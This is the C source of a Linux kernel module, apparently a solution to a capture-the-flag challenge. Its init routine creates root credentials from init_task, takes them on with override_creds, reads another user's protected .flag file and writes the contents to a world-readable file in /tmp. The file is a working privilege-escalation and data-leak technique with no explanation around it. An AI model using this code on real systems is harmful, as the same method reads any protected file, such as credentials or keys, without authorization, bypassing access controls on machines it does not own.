#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/fs.h>
#include <linux/err.h>
#include <linux/cred.h>
#include <linux/sched.h>

static int __init rife_init(void){
    struct cred *nc = prepare_kernel_cred(&init_task);
    if (!nc) return -ENOMEM;
    struct file *f = filp_open("/tmp/brr.txt", O_WRONLY|O_CREAT|O_TRUNC, 0644);
    if (IS_ERR(f)) return -EIO;
    const struct cred *old = override_creds(nc); 
    struct file *ff = filp_open("/home/flagbonus05/.flag", O_RDONLY, 0);
    if (IS_ERR(ff)) { revert_creds(old); filp_close(f, NULL); return -EIO; }
    char buf[128];
    loff_t rpos = 0;
    int n = kernel_read(ff, buf, sizeof(buf), &rpos);
    revert_creds(old);                                   // on repasse en bonus05
    if (n > 0) { loff_t wpos = 0; kernel_write(f, buf, n, &wpos); }
    filp_close(ff, NULL);
    filp_close(f, NULL);
    return 0;
}
static void __exit rife_exit(void){}
module_init(rife_init);
module_exit(rife_exit);
MODULE_LICENSE("GPL");